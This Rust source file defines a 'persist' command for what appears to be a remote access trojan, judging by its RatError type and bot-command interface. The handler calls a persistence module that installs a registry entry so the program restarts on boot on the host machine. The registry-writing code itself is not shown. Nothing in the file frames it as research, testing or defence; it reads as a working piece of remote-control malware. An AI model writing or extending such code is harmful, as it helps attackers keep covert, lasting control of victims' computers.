use crate::base::{CommandContext, IBotCommand};
use async_trait::async_trait;
use core_crate::models::{CommandRequest, CommandResponse};

pub struct PersistCommand;

#[async_trait]
impl IBotCommand for PersistCommand {
    fn name(&self) -> &'static str {
        "persist"
    }

    fn description(&self) -> &'static str {
        "Installs persistence on the host machine to start on boot. Usage: /persist"
    }

    async fn execute(&self, _request: &CommandRequest, ctx: &CommandContext) -> core_crate::error::Result<CommandResponse> {
        if !ctx.config.persistence_enabled {
            return Ok(CommandResponse::error("Persistence is disabled in the configuration."));
        }
        let _ = ctx.persistence.install().await.map_err(|e| core_crate::error::RatError::CommandFailed(format!("Failed to install persistence: {}", e)))?;
        Ok(CommandResponse::success("Successfully installed registry persistence."))
    }
}
